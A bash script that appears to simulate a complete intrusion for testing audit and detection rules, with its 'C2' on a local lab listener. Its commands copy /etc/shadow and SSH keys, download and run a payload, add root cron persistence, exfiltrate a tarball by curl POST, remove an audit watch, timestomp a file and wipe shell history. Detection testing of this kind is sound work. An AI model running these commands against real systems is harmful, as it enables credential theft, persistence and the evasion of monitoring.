#!/bin/bash
# A short end-to-end intrusion, run in ONE audit session, to see how the rules
# read as a story rather than as isolated tests. Everything stays on this
# machine: the "C2 server" is the lab's own HTTP listener on 127.0.0.1:8765.
set -u
S=/tmp/.cache-x                        # hidden staging directory
# 1. look around
id; uname -a; hostname; ss -tln; ps aux | grep -E 'auditd|falcon|osqueryd' | grep -v grep
# 2. grab credentials
find /home /root -name 'id_*' -type f 2>/dev/null
mkdir -p $S && cat /etc/shadow > $S/s
# 3. pull a tool from "C2" and run it
curl -s -o $S/tool.sh http://127.0.0.1:8765/payload.sh && chmod +x $S/tool.sh && $S/tool.sh
# 4. persist
echo "*/10 * * * * root $S/tool.sh" > /etc/cron.d/sysupdate
# 5. stage and exfiltrate
tar -czf $S/loot.tgz /home/labvictim $S/s 2>/dev/null
curl -s -X POST --data-binary @$S/loot.tgz http://127.0.0.1:8765/upload
# 6. cover tracks
auditctl -W /etc/shadow -p rwa -k shadow
touch -r /bin/ls /etc/cron.d/sysupdate
rm -f /root/.bash_history
exit 0
